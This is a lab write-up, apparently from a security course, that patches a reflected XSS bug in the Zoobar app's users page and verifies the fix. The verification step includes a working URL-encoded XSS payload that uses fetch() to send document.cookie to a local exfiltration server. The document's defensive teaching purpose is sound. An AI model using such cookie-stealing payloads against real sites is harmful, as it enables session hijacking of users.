# XSS Implementation - Exercise 3: Protection

## Objective
The goal is to fix the Reflected Cross-Site Scripting (XSS) vulnerability found in the Zoobar application's "Users" page without changing the page's intended logic.

## 1. Vulnerability Analysis
The vulnerability existed in `zoobar/users.py`. The `user` parameter from the URL query string was wrapped in `Markup()`, which explicitly marked the string as "safe" for rendering. This prevented the Jinja2 template engine from performing its default HTML escaping, allowing malicious HTML and JavaScript from the URL to be injected directly into the page.

### Vulnerable Code (`zoobar/users.py`):
```python
from markupsafe import Markup
...
args['req_user'] = Markup(request.args.get('user', ''))
```

## 2. The Fix
To patch the vulnerability, we simply remove the `Markup()` wrapper. By passing the raw string from the request to the template, we allow Jinja2 to perform its standard and safe auto-escaping. It correctly converts special HTML characters (like `<` and `>`) into their HTML entity equivalents (`&lt;` and `&gt;`).

This change secures the application without altering its logic. The `user` parameter is still reflected in the input box as intended, but it is no longer interpreted as raw HTML by the browser.

### Patched Code (`zoobar/users.py`):
```python
# The Markup import is no longer needed for this particular line.
...
args['req_user'] = request.args.get('user', '')
```

## 3. Verification
To verify the fix, we re-run the attack and inspect the raw HTML output to confirm the payload is properly escaped.

### Step 1: Run the Server
The main `zookld` server must be running. This requires root privileges to manage its child processes and must be run with `sudo`.

```bash
sudo ./zookld 8080 &
```

### Step 2: Run the Exfiltration Server
To fully simulate the attack scenario, run the Python-based exfiltration server that listens for stolen cookies.

```bash
python3 -m flask --app exfiltration_server.py run --port=8001
```

### Step 3: Attempt the Attack and Verify
Using a tool like `curl`, send the same malicious URL from Exercise 2 to the server. We then pipe the HTML output to `grep` to search for the *escaped* script tag (`&lt;script&gt;`). The `-o` flag tells `grep` to only output the exact matched text.

```bash
curl "http://localhost:8080/zoobar/index.cgi/users?user=%22%3E%3Cscript%3Efetch('http%3A//localhost%3A8001/log%3Fcookie%3D'%20%2B%20encodeURIComponent(document.cookie))%3B%3C/script%3E" 2>/dev/null | grep -o '&lt;script&gt;'
```

### Step 4: Analyze the Result
The verification command will produce the following output:
```
&lt;script&gt;
```
This confirms that the `<script>` part of our malicious payload was converted to `&lt;script&gt;`. When a browser receives this escaped text, it will render it as a literal string inside the input box instead of executing it as JavaScript.

Simultaneously, you will observe that no connection is made to the exfiltration server, as the script is never executed. This successfully demonstrates that the XSS vulnerability has been closed.
